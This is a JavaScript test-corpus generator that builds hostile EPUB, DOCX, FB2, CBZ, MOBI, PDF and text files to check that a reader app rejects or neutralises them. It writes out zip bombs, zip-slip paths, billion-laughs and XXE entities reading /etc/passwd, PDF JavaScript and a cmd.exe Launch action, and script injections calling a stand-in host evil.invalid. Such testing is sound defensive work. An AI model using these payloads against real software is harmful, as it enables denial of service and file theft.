// SPDX-License-Identifier: GPL-3.0-or-later
// A corpus of hostile files, generated here and never committed (test/hostile/out/ is gitignored).
// Nothing in it is a real document: every byte is made by this script, so no copyrighted file can end
// up in the repository. `node test/hostile/make-hostile.mjs` writes the corpus to test/hostile/out/;
// the tests import CASES and build each file in memory, one at a time.
//
// A case says how to open the file (`path`), what to build (`make`), and what must hold afterwards:
//   mustErr   the open must fail with one of these DocumentError / BackupError codes
//   mustOk    the open must succeed
//   (neither) it may succeed or fail with a plain error code; it must never hang, crash or run anything
//   notIn     text that must never appear in what was read (script text, file contents, ...)
//   maxChars  the most text that may come out
import { zipSync, unzipSync, zlibSync, strToU8 } from 'fflate';
import { mkdirSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { makePdf, column, sentence } from '../fixtures/make-pdf.js';

const HERE = dirname(fileURLToPath(import.meta.url));
export const OUT_DIR = join(HERE, 'out');

// ---- small builders ----------------------------------------------------------------------------
const enc = (s) => strToU8(s);
const XHTML = (body, head = '') => `<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>x</title>${head}</head><body>${body}</body></html>`;
const CONTAINER = '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>';
const PNG = Uint8Array.from(atob('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='), (c) => c.charCodeAt(0));
const SENTENCE = 'The committee reviewed the waterfront plan and asked staff to report back in the spring. ';
const repeatBytes = (unit, total) => {
  const u = enc(unit);
  const out = new Uint8Array(total);
  for (let i = 0; i < total; i += u.length) out.set(u.subarray(0, Math.min(u.length, total - i)), i);
  return out;
};
const repeatStr = (unit, n) => unit.repeat(n);

/** A small valid EPUB. `chapters` maps file names (under OEBPS/) to XHTML; `files` adds raw entries; `opf` and `container` replace those parts. */
function epub({ chapters = { 'c1.xhtml': XHTML('<h1>One</h1><p>It was a quiet morning. The kettle sang.</p><p>Nobody came.</p>') }, files = {}, opf, container, level = 6 } = {}) {
  const names = Object.keys(chapters);
  const manifest = names.map((n, i) => `<item id="c${i}" href="${n}" media-type="application/xhtml+xml"/>`).join('');
  const spine = names.map((n, i) => `<itemref idref="c${i}"/>`).join('');
  const pkg = opf ?? `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">urn:uuid:1</dc:identifier><dc:title>Hostile Test Book</dc:title><dc:creator>Nobody</dc:creator><dc:language>en</dc:language></metadata><manifest>${manifest}</manifest><spine>${spine}</spine></package>`;
  const entries = {
    mimetype: [enc('application/epub+zip'), { level: 0 }],
    'META-INF/container.xml': enc(container ?? CONTAINER),
    'OEBPS/content.opf': enc(pkg),
    ...Object.fromEntries(Object.entries(chapters).map(([n, x]) => [`OEBPS/${n}`, typeof x === 'string' ? enc(x) : x])),
    ...Object.fromEntries(Object.entries(files).map(([n, x]) => [n, typeof x === 'string' ? enc(x) : x])),
  };
  return zipSync(entries, { level });
}

const BILLION = '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;"><!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;"><!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;"><!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;"><!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;"><!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;"><!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">]>';
const XXE = '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd"><!ENTITY remote SYSTEM "http://evil.invalid/steal">]>';
const SCRIPT_SENTINEL = 'globalThis.__HOSTILE_RAN=1;window.__HOSTILE_RAN=1;parent.__HOSTILE_RAN=1;top.__HOSTILE_RAN=1;fetch("http://evil.invalid/x")';

/** Valid base for a minimal Word file. */
function docx({ body, extra = {}, level = 6 } = {}) {
  const document = body ?? '<w:p><w:r><w:t>A short paragraph in a Word file.</w:t></w:r></w:p><w:p><w:r><w:t>Another one follows.</w:t></w:r></w:p>';
  return zipSync({
    '[Content_Types].xml': enc('<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>'),
    '_rels/.rels': enc('<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>'),
    'word/document.xml': enc(`<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${document}</w:body></w:document>`),
    ...extra,
  }, { level });
}

const wpara = (t) => `<w:p><w:r><w:t>${t}</w:t></w:r></w:p>`;

function fb2(body, head = '') {
  return enc(`<?xml version="1.0" encoding="utf-8"?>${head}<FictionBook xmlns="http://www.gribuser.ru/xml/fictionbook/2.0"><description><title-info><genre>prose</genre><author><first-name>No</first-name><last-name>Body</last-name></author><book-title>Hostile FB2</book-title><lang>en</lang></title-info></description><body>${body}</body></FictionBook>`);
}

/** Patches the uncompressed size in every central-directory header of a zip (a lie about the size). */
function lieAboutSize(zip, size) {
  const out = Uint8Array.from(zip);
  const dv = new DataView(out.buffer);
  for (let i = 0; i + 46 < out.length; i++) {
    if (dv.getUint32(i, true) === 0x02014b50) dv.setUint32(i + 24, size >>> 0, true);
  }
  return out;
}

// ---- PDF builders (raw, so they can be broken) -------------------------------------------------
const latin1 = (s) => Uint8Array.from(s, (c) => c.charCodeAt(0) & 0xff);

/** Assembles objects into a PDF with a correct xref. `objs[0]` is object 1. */
function rawPdf(objs, { trailerExtra = '', root = 1 } = {}) {
  let out = '%PDF-1.7\n';
  const offs = [];
  objs.forEach((o, i) => {
    offs.push(out.length);
    out += `${i + 1} 0 obj\n${o}\nendobj\n`;
  });
  const xref = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offs.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}trailer\n<< /Size ${objs.length + 1} /Root ${root} 0 R ${trailerExtra} >>\nstartxref\n${xref}\n%%EOF\n`;
  return latin1(out);
}

const goodPdf = () => makePdf([column(Array.from({ length: 8 }, (_, i) => ({ text: sentence('Paragraph', 45, i) })), 72, 720, { max: 70 }).items]);

const JS_STREAM = Array.from({ length: 30 }, (_, i) => `BT /F1 12 Tf 72 ${740 - i * 18} Td (${sentence('Line', 12, i)}) Tj ET`).join('\n');

function pdfWithJavaScript() {
  const js = 'app.alert("hostile"); this.submitForm("http://evil.invalid/x"); app.launchURL("http://evil.invalid/y", true);';
  return rawPdf([
    `<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (${js}) >> /AA << /WC << /S /JavaScript /JS (${js}) >> >> /Names << /JavaScript << /Names [(a) << /S /JavaScript /JS (${js}) >>] >> >> >>`,
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R /Annots [6 0 R 7 0 R] /AA << /O << /S /JavaScript /JS (app.alert(1)) >> >> >>',
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    `<< /Length ${JS_STREAM.length} >>\nstream\n${JS_STREAM}\nendstream`,
    '<< /Type /Annot /Subtype /Link /Rect [72 690 300 710] /A << /S /Launch /F (cmd.exe) /P (/c calc) >> >>',
    '<< /Type /Annot /Subtype /Link /Rect [72 690 300 710] /A << /S /URI /URI (http://evil.invalid/z) >> >>',
  ]);
}

function pdfManyPages(n) {
  const objs = ['<< /Type /Catalog /Pages 2 0 R >>', `<< /Type /Pages /Kids [${Array.from({ length: n }, (_, i) => `${i + 3} 0 R`).join(' ')}] /Count ${n} >>`];
  for (let i = 0; i < n; i++) objs.push('<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>');
  return rawPdf(objs);
}

function pdfGiantPage() {
  return rawPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 1000000000 1000000000] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>',
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    '<< /Length 60 >>\nstream\nBT /F1 12 Tf 72 700 Td (Text on an absurdly large page.) Tj ET\nendstream',
  ]);
}

function pdfEncrypted() {
  const hex32 = '00'.repeat(32);
  return rawPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>',
    `<< /Filter /Standard /V 1 /R 2 /O <${hex32}> /U <${hex32}> /P -4 >>`,
  ], { trailerExtra: '/Encrypt 4 0 R /ID [<00112233445566778899aabbccddeeff> <00112233445566778899aabbccddeeff>]' });
}

function pdfDeepArray(depth) {
  return rawPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Junk ${'['.repeat(depth)}${']'.repeat(depth)} >>`,
  ]);
}

function pdfLongString(chars) {
  const text = `(${'w'.repeat(chars)})`;
  const stream = `BT /F1 12 Tf 72 700 Td ${text} Tj ET`;
  return rawPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>',
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
    `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`,
  ]);
}

function pdfStreamBomb(bytes) {
  // A FlateDecode content stream that expands to `bytes` of spaces.
  const deflated = zlibSync(repeatBytes(' ', bytes), { level: 9 });
  const head = latin1(`%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>\nendobj\n4 0 obj\n<< /Length ${deflated.length} /Filter /FlateDecode >>\nstream\n`);
  const tail = latin1('\nendstream\nendobj\ntrailer\n<< /Size 5 /Root 1 0 R >>\n%%EOF\n');
  const out = new Uint8Array(head.length + deflated.length + tail.length);
  out.set(head, 0);
  out.set(deflated, head.length);
  out.set(tail, head.length + deflated.length);
  return out;
}

// ---- backups -------------------------------------------------------------------------------------
const backup = (o) => enc(JSON.stringify({ app: 'lector', format: 1, createdAt: 1, prefs: null, history: [], notes: [], ...o }));
const goodItem = (over = {}) => ({ id: 'text:abc', kind: 'text', url: '', title: 'A note', source: '', blocks: [{ id: 0, type: 'paragraph', text: 'Hello there. This is a saved item.' }], position: 0, sentences: 2, addedAt: 1, openedAt: 1, ...over });

// ---- the cases -------------------------------------------------------------------------------------
/** @typedef {{id: string, file: string, path: 'doc'|'book'|'html'|'backup', mime?: string, make: () => Uint8Array, mustErr?: string[], mustOk?: boolean, notIn?: (string|RegExp)[], maxChars?: number, big?: boolean}} Case */

/** @type {Case[]} */
export const CASES = [];
const add = (c) => CASES.push({ mime: '', ...c });
/** An EPUB-shaped case, opened both as a document and through foliate. */
const addEpub = (id, make, o = {}) => {
  add({ id: `${id}/doc`, file: `${id}.epub`, path: 'doc', make, ...o });
  add({ id: `${id}/book`, file: `${id}.epub`, path: 'book', make, ...o });
};

// -- zip bombs and structure --
addEpub('epub-baseline', () => epub(), { mustOk: true });
addEpub('zip-bomb-one-part', () => epub({ files: { 'OEBPS/big.xhtml': repeatBytes(SENTENCE, 64 * 1024 * 1024) } }), { mustErr: ['too-big'], big: true });
addEpub('zip-bomb-total', () => epub({ files: Object.fromEntries(Array.from({ length: 6 }, (_, i) => [`OEBPS/b${i}.xhtml`, repeatBytes(`${SENTENCE}${i}`, 39 * 1024 * 1024)])), level: 1 }), { mustErr: ['too-big'], big: true });
addEpub('zip-ratio-bomb', () => epub({ files: { 'OEBPS/zeros.xhtml': new Uint8Array(8 * 1024 * 1024) } }), { mustErr: ['too-big'] });
addEpub('zip-many-entries', () => epub({ files: Object.fromEntries(Array.from({ length: 25_000 }, (_, i) => [`OEBPS/img/${i}.png`, PNG])), level: 0 }), { mustErr: ['too-big'] });
addEpub('zip-declares-two-gigabytes', () => lieAboutSize(epub(), 0x7fffffff), { mustErr: ['too-big', 'unreadable'] });
addEpub('zip-declares-too-little', () => lieAboutSize(epub(), 10));
addEpub('zip-deep-names', () => epub({ files: { [`${'d/'.repeat(240)}x.xhtml`]: XHTML('<p>Deep.</p>'), [`${'d/'.repeat(400)}y.xhtml`]: XHTML('<p>Too deep to keep.</p>') } }), { mustOk: true });
addEpub('zip-slip-names', () => epub({
  files: {
    '../../evil.xhtml': XHTML('<p>EVIL-SLIP-ONE</p>'),
    '/etc/evil.xhtml': XHTML('<p>EVIL-SLIP-TWO</p>'),
    'a/../../evil.xhtml': XHTML('<p>EVIL-SLIP-THREE</p>'),
    'C:\\evil.xhtml': XHTML('<p>EVIL-SLIP-FOUR</p>'),
    'META-INF\\container.xml': enc('<container><rootfiles><rootfile full-path="evil.opf"/></rootfiles></container>'),
    'OEBPS/..\\..\\evil.xhtml': XHTML('<p>EVIL-SLIP-FIVE</p>'),
  },
  opf: `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">x</dc:identifier><dc:title>Slip</dc:title></metadata><manifest><item id="c0" href="c1.xhtml" media-type="application/xhtml+xml"/><item id="e1" href="../../evil.xhtml" media-type="application/xhtml+xml"/><item id="e2" href="/etc/evil.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c0"/><itemref idref="e1"/><itemref idref="e2"/></spine></package>`,
  chapters: { 'c1.xhtml': XHTML('<p>The real chapter text is here.</p>') },
}), { notIn: [/EVIL-SLIP/] });
addEpub('zip-truncated', () => { const z = epub(); return z.subarray(0, Math.floor(z.length / 2)); });
addEpub('zip-garbage', () => Uint8Array.from([0x50, 0x4b, 3, 4, ...Array.from({ length: 5000 }, (_, i) => (i * 7919 + 13) & 0xff)]));
addEpub('zip-no-container', () => zipSync({ mimetype: [enc('application/epub+zip'), { level: 0 }], 'OEBPS/c1.xhtml': enc(XHTML('<p>Orphan.</p>')) }));
addEpub('epub-opf-missing', () => zipSync({ mimetype: [enc('application/epub+zip'), { level: 0 }], 'META-INF/container.xml': enc(CONTAINER) }));
addEpub('epub-empty-spine', () => epub({ opf: '<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf"><metadata/><manifest/><spine/></package>' }));

// -- XML entity attacks --
addEpub('xml-billion-laughs-chapter', () => epub({ chapters: { 'c1.xhtml': `<?xml version="1.0"?>${BILLION}<html xmlns="http://www.w3.org/1999/xhtml"><body><p>&lol9;</p></body></html>` } }), { maxChars: 1_000_000, notIn: [/(lol){1000}/] });
addEpub('xml-billion-laughs-opf', () => epub({ opf: `<?xml version="1.0"?>${BILLION}<package xmlns="http://www.idpf.org/2007/opf"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>&lol9;</dc:title></metadata><manifest><item id="c0" href="c1.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c0"/></spine></package>` }), { mustErr: ['unreadable'], maxChars: 1_000_000 });
addEpub('xml-billion-laughs-container', () => epub({ container: `<?xml version="1.0"?>${BILLION}<container xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf">&lol9;</rootfile></rootfiles></container>` }), { mustErr: ['unreadable'] });
add({ id: 'xml-billion-laughs-ncx/book', file: 'ncx.epub', path: 'book', make: () => epub({ files: { 'OEBPS/toc.ncx': `<?xml version="1.0"?>${BILLION}<ncx xmlns="http://www.daisy.org/z3986/2005/ncx/"><navMap><navPoint><navLabel><text>&lol9;</text></navLabel><content src="c1.xhtml"/></navPoint></navMap></ncx>` } }), mustErr: ['unreadable'] });
addEpub('xml-external-entity-chapter', () => epub({ chapters: { 'c1.xhtml': `<?xml version="1.0"?>${XXE}<html xmlns="http://www.w3.org/1999/xhtml"><body><p>Before. &xxe; &remote; After.</p></body></html>` } }), { notIn: [/root:/, /nologin/] });
addEpub('xml-external-entity-opf', () => epub({ opf: `<?xml version="1.0"?>${XXE}<package xmlns="http://www.idpf.org/2007/opf"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:title>&xxe;</dc:title></metadata><manifest><item id="c0" href="c1.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c0"/></spine></package>` }), { mustErr: ['unreadable'], notIn: [/root:/] });
addEpub('xml-deep-nesting-opf', () => epub({ opf: `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf"><metadata>${'<a>'.repeat(100_000)}${'</a>'.repeat(100_000)}</metadata><manifest><item id="c0" href="c1.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c0"/></spine></package>` }), { mustErr: ['unreadable'] });
addEpub('xml-deep-nesting-chapter', () => epub({ chapters: { 'c1.xhtml': XHTML(`<p>Start.</p>${'<div>'.repeat(100_000)}buried text${'</div>'.repeat(100_000)}`) } }), { maxChars: 2_100_000 });

// -- active content in a book --
const ACTIVE = XHTML(
  `<p onclick="${SCRIPT_SENTINEL}" onmouseover="${SCRIPT_SENTINEL}">Visible book text.</p>
<script>${SCRIPT_SENTINEL}</script>
<a href="javascript:${SCRIPT_SENTINEL}">click</a>
<a href="data:text/html,&lt;script&gt;${SCRIPT_SENTINEL}&lt;/script&gt;">data</a>
<iframe src="http://evil.invalid/frame"></iframe><object data="http://evil.invalid/o"></object><embed src="http://evil.invalid/e"/>
<img src="http://evil.invalid/track.png" onerror="${SCRIPT_SENTINEL}"/>
<svg xmlns="http://www.w3.org/2000/svg"><script>${SCRIPT_SENTINEL}</script><image href="http://evil.invalid/s.png"/><a xlink:href="javascript:${SCRIPT_SENTINEL}" xmlns:xlink="http://www.w3.org/1999/xlink"><text>svg link</text></a></svg>
<form action="http://evil.invalid/post"><input name="x"/></form>`,
  `<base href="http://evil.invalid/"/><meta http-equiv="refresh" content="0;url=http://evil.invalid/"/><link rel="stylesheet" href="http://evil.invalid/a.css"/><style>@import url(http://evil.invalid/b.css); body{background:url(http://evil.invalid/c.png)}</style><script>${SCRIPT_SENTINEL}</script>`,
);
addEpub('active-content', () => epub({ chapters: { 'c1.xhtml': ACTIVE } }), { notIn: [/__HOSTILE_RAN/, /evil\.invalid/] });
addEpub('remote-css-and-images', () => epub({ chapters: { 'c1.xhtml': XHTML('<p>Text after remote things.</p><img src="//evil.invalid/p.png"/>', '<link rel="stylesheet" href="https://evil.invalid/x.css"/><style>@import "https://evil.invalid/y.css";</style>') } }), { mustOk: true });

// -- sizes inside a book --
addEpub('huge-paragraph', () => epub({ chapters: { 'c1.xhtml': XHTML(`<p>${repeatStr(SENTENCE, 60_000)}</p>`) } }), { maxChars: 2_100_000 });
addEpub('one-megabyte-word', () => epub({ chapters: { 'c1.xhtml': XHTML(`<p>Before ${'x'.repeat(1_000_000)} after.</p>`) } }), { maxChars: 2_100_000 });
addEpub('three-hundred-thousand-paragraphs', () => epub({ chapters: { 'c1.xhtml': XHTML('<p>Line.</p>'.repeat(300_000)) } }), { maxChars: 2_100_000 });
addEpub('deep-html-chapter', () => epub({ chapters: { 'c1.html': `<html><body>${'<div>'.repeat(60_000)}deep${'</div>'.repeat(60_000)}</body></html>` } }), { maxChars: 2_100_000 });

// -- FB2, FBZ, CBZ, MOBI (book path only) --
const addBook = (id, file, make, o = {}) => add({ id: `${id}/book`, file, path: 'book', make, ...o });
addBook('fb2-baseline', 'baseline.fb2', () => fb2('<section><title><p>One</p></title><p>A paragraph in a FictionBook file. It has two sentences.</p></section>'), { mustOk: true });
addBook('fb2-billion-laughs', 'laughs.fb2', () => fb2('<section><p>&lol9;</p></section>', BILLION), { mustErr: ['unreadable'] });
addBook('fb2-external-entity', 'xxe.fb2', () => fb2('<section><p>Before &xxe; after.</p></section>', XXE), { mustErr: ['unreadable'], notIn: [/root:/] });
addBook('fb2-deep-nesting', 'deep.fb2', () => fb2(`${'<section>'.repeat(50_000)}<p>deep</p>${'</section>'.repeat(50_000)}`), { mustErr: ['unreadable'] });
addBook('fb2-script', 'script.fb2', () => fb2(`<section><p>Plain text.</p><p><a l:href="javascript:${SCRIPT_SENTINEL}" xmlns:l="http://www.w3.org/1999/xlink">x</a></p></section><script>${SCRIPT_SENTINEL}</script>`), { notIn: [/__HOSTILE_RAN/] });
addBook('fb2-zip-bomb', 'bomb.fb2.zip', () => zipSync({ 'book.fb2': repeatBytes('<p>x</p>', 64 * 1024 * 1024) }), { mustErr: ['too-big'], big: true });
addBook('cbz-baseline', 'baseline.cbz', () => zipSync({ '001.png': PNG, '002.png': PNG }), { mime: 'application/vnd.comicbook+zip', mustOk: true });
addBook('cbz-many-entries', 'many.cbz', () => zipSync(Object.fromEntries(Array.from({ length: 25_000 }, (_, i) => [`${String(i).padStart(6, '0')}.png`, PNG])), { level: 0 }), { mime: 'application/vnd.comicbook+zip', mustErr: ['too-big'] });
addBook('cbz-ratio-bomb', 'bomb.cbz', () => zipSync({ '001.png': new Uint8Array(32 * 1024 * 1024) }), { mime: 'application/vnd.comicbook+zip', mustErr: ['too-big'] });
addBook('cbz-slip-names', 'slip.cbz', () => zipSync({ '../../001.png': PNG, '/abs/002.png': PNG, '003.png': PNG }), { mime: 'application/vnd.comicbook+zip' });
addBook('mobi-garbage', 'garbage.mobi', () => { const b = new Uint8Array(4096); for (let i = 0; i < b.length; i++) b[i] = (i * 31 + 7) & 0xff; b.set(enc('BOOKMOBI'), 60); return b; });
addBook('mobi-huge-record-count', 'records.mobi', () => { const b = new Uint8Array(512); b.set(enc('BOOKMOBI'), 60); const v = new DataView(b.buffer); v.setUint16(76, 65535); v.setUint32(78, 200); return b; });
addBook('mobi-truncated-header', 'short.mobi', () => { const b = new Uint8Array(110); b.set(enc('BOOKMOBI'), 60); return b; });
addBook('unknown-binary-as-book', 'random.epub', () => Uint8Array.from({ length: 20_000 }, (_, i) => (i * 2654435761) >>> 24));

// -- Word --
add({ id: 'docx-baseline/doc', file: 'baseline.docx', path: 'doc', make: () => docx(), mustOk: true });
add({ id: 'docx-zip-bomb/doc', file: 'bomb.docx', path: 'doc', make: () => docx({ extra: { 'word/big.xml': repeatBytes('<w:p/>', 64 * 1024 * 1024) } }), mustErr: ['too-big'], big: true });
add({ id: 'docx-media-bomb/doc', file: 'media.docx', path: 'doc', make: () => docx({ extra: { 'word/media/image1.png': new Uint8Array(64 * 1024 * 1024) } }), mustErr: ['too-big'] });
add({ id: 'docx-billion-laughs/doc', file: 'laughs.docx', path: 'doc', make: () => zipSync({ ...unzipLike(docx()), 'word/document.xml': enc(`<?xml version="1.0"?>${BILLION}<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${wpara('&lol9;')}</w:body></w:document>`) }), mustErr: ['unreadable'], maxChars: 1_000_000 });
add({ id: 'docx-billion-laughs-styles/doc', file: 'laughs-styles.docx', path: 'doc', make: () => docx({ extra: { 'word/styles.xml': enc(`<?xml version="1.0"?>${BILLION}<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:style w:styleId="a"><w:name w:val="&lol9;"/></w:style></w:styles>`) } }), mustErr: ['unreadable'] });
add({ id: 'docx-external-entity/doc', file: 'xxe.docx', path: 'doc', make: () => zipSync({ ...unzipLike(docx()), 'word/document.xml': enc(`<?xml version="1.0"?>${XXE}<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>${wpara('Before &xxe; after.')}</w:body></w:document>`) }), mustErr: ['unreadable'], notIn: [/root:/] });
add({ id: 'docx-deep-nesting/doc', file: 'deep.docx', path: 'doc', make: () => docx({ body: `${'<w:sdt><w:sdtContent>'.repeat(60_000)}${wpara('deep')}${'</w:sdtContent></w:sdt>'.repeat(60_000)}` }), mustErr: ['unreadable'] });
add({ id: 'docx-huge-paragraph/doc', file: 'huge.docx', path: 'doc', make: () => docx({ body: wpara(repeatStr(SENTENCE, 60_000)) }), maxChars: 2_100_000 });
add({ id: 'docx-many-paragraphs/doc', file: 'many.docx', path: 'doc', make: () => docx({ body: wpara('Line.').repeat(250_000) }), maxChars: 2_100_000 });
add({ id: 'docx-truncated/doc', file: 'truncated.docx', path: 'doc', make: () => { const z = docx(); return z.subarray(0, Math.floor(z.length * 0.6)); } });
add({ id: 'docx-field-codes/doc', file: 'fields.docx', path: 'doc', make: () => docx({ body: '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> INCLUDETEXT "file:///etc/passwd" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r><w:r><w:t>Visible.</w:t></w:r></w:p><w:p><w:hyperlink r:id="x" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:r><w:t>link text</w:t></w:r></w:hyperlink></w:p>' }), notIn: [/root:/, /INCLUDETEXT/] });

// -- plain text and markdown --
add({ id: 'txt-empty/doc', file: 'empty.txt', path: 'doc', make: () => new Uint8Array(0), mustErr: ['no-text'] });
add({ id: 'txt-blank/doc', file: 'blank.txt', path: 'doc', make: () => enc(' \n\t\n  \n'), mustErr: ['no-text'] });
add({ id: 'txt-ten-million-newlines/doc', file: 'newlines.txt', path: 'doc', make: () => repeatBytes('\n', 10_000_000), mustErr: ['no-text'], big: true });
add({ id: 'txt-binary/doc', file: 'binary.txt', path: 'doc', make: () => Uint8Array.from({ length: 50_000 }, (_, i) => (i * 2654435761) >>> 24), mustErr: ['unsupported'] });
add({ id: 'txt-nul-bytes/doc', file: 'nul.txt', path: 'doc', make: () => enc('Ordinary text with a NUL \u0000 in the middle. And a bell \u0007 and escape \u001b[31m codes. More text follows here.'), mustOk: true, notIn: [/\u0000/, /\u0007/, /\u001b/] });
add({ id: 'txt-control-characters/doc', file: 'control.txt', path: 'doc', make: () => enc(`${'A plain sentence of ordinary words. '.repeat(150)}Before ${Array.from({ length: 32 }, (_, i) => String.fromCharCode(i)).join('')}${String.fromCharCode(0x7f, 0x80, 0x85, 0x9f)} after. A second sentence.`), mustOk: true, notIn: [/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/] });
add({ id: 'txt-bidi-overrides/doc', file: 'bidi.txt', path: 'doc', make: () => enc('The invoice says \u202Egpj.exe\u202C and \u2066hidden\u2069 \u200Fmarks\u200E too. Tag chars: \u{E0041}\u{E0042} end.'), mustOk: true, notIn: [/[\u202a-\u202e\u2066-\u2069\u200e\u200f]/u, /[\u{E0000}-\u{E007F}]/u] });
add({ id: 'txt-giant-line/doc', file: 'giant-line.txt', path: 'doc', make: () => repeatBytes(SENTENCE, 10_000_000), mustOk: true, maxChars: 2_100_000, big: true });
add({ id: 'txt-one-megabyte-word/doc', file: 'word.txt', path: 'doc', make: () => enc(`start ${'x'.repeat(1_000_000)} end`), mustOk: true, notIn: [/\S{201}/] });
add({ id: 'txt-cr-only/doc', file: 'cr.txt', path: 'doc', make: () => enc('First line.\rSecond line.\rThird line.'), mustOk: true });
add({ id: 'txt-over-the-limit/doc', file: 'huge.txt', path: 'doc', make: () => new Uint8Array(60 * 1024 * 1024 + 1).fill(97), mustErr: ['too-big'], big: true });
add({ id: 'md-heading-flood/doc', file: 'headings.md', path: 'doc', make: () => enc(repeatStr('# Heading\n', 300_000)), mustOk: true, maxChars: 2_100_000 });
add({ id: 'md-hash-run/doc', file: 'hashes.md', path: 'doc', make: () => enc(`${'#'.repeat(500_000)} text\n`), mustOk: true });

// -- wrong extensions: the bytes decide --
add({ id: 'pdf-named-txt/doc', file: 'really-a-pdf.txt', path: 'doc', make: goodPdf, mustOk: true });
add({ id: 'epub-named-pdf/doc', file: 'really-an-epub.pdf', path: 'doc', make: () => epub(), mustOk: true });
add({ id: 'docx-named-epub/doc', file: 'really-a-docx.epub', path: 'doc', make: () => docx(), mustOk: true });
add({ id: 'text-named-pdf/doc', file: 'really-text.pdf', path: 'doc', make: () => enc('Just some text with a pdf name.'), mustErr: ['unsupported'] });
